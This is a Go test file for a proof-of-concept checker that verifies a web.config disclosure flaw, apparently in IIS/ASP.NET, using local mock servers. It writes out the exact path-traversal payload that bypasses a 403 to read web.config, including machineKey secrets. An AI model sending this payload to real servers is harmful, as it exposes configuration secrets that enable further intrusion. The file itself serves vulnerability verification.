package poc

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func TestAttackPath105519(t *testing.T) {
	got := AttackPath105519("web.config", "abc123")
	want := "/(X(A))/web.config.js/ssssss/..?\\..\\\\\\?rid=abc123"
	if got != want {
		t.Fatalf("attack path:\n got %q\nwant %q", got, want)
	}
}

func TestVerify105519Disclosed(t *testing.T) {
	configBody := "<?xml version=\"1.0\"?>\n<configuration>\n  <system.web>\n    <machineKey validationKey=\"ABC\" />\n  </system.web>\n</configuration>\n"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.HasPrefix(r.URL.Path, "/web.config"):
			w.WriteHeader(http.StatusForbidden)
			_, _ = w.Write([]byte("forbidden"))
		case strings.Contains(r.RequestURI, "web.config.js/ssssss/"):
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(configBody))
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	t.Cleanup(srv.Close)

	got := Verify105519(context.Background(), siteOf(t, srv.URL), 2*time.Second)
	if !got.Verified {
		t.Fatalf("expected verified disclosure, got: %+v", got)
	}
	if !strings.Contains(got.Stdout, "web.config disclosed") {
		t.Fatalf("stdout: %q", got.Stdout)
	}
	if got.ReadStatus != http.StatusOK {
		t.Fatalf("read status: %d", got.ReadStatus)
	}
}

func TestVerify105519NotVulnerable(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.Contains(r.RequestURI, "web.config.js/ssssss/") {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		w.WriteHeader(http.StatusForbidden)
	}))
	t.Cleanup(srv.Close)

	got := Verify105519(context.Background(), siteOf(t, srv.URL), 2*time.Second)
	if got.Verified {
		t.Fatalf("expected not verified: %+v", got)
	}
	if !strings.Contains(got.Reason, "not vulnerable") {
		t.Fatalf("reason: %q", got.Reason)
	}
}

func TestVerify105519ControlFailsWhenDirectReturnsContent(t *testing.T) {
	configBody := "<configuration><system.web></system.web></configuration>"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(configBody))
	}))
	t.Cleanup(srv.Close)

	got := Verify105519(context.Background(), siteOf(t, srv.URL), 2*time.Second)
	if got.Verified {
		t.Fatalf("expected not verified: %+v", got)
	}
	if !strings.Contains(strings.ToLower(got.Reason), "control failed") {
		t.Fatalf("reason: %q", got.Reason)
	}
}

func TestVerify105519RejectsNonConfigBody(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.Contains(r.RequestURI, "web.config.js/ssssss/") {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("<html><body>login page</body></html>"))
			return
		}
		w.WriteHeader(http.StatusForbidden)
	}))
	t.Cleanup(srv.Close)

	got := Verify105519(context.Background(), siteOf(t, srv.URL), 2*time.Second)
	if got.Verified {
		t.Fatalf("expected not verified: %+v", got)
	}
	if !strings.Contains(got.Reason, "did not look like") {
		t.Fatalf("reason: %q", got.Reason)
	}
}
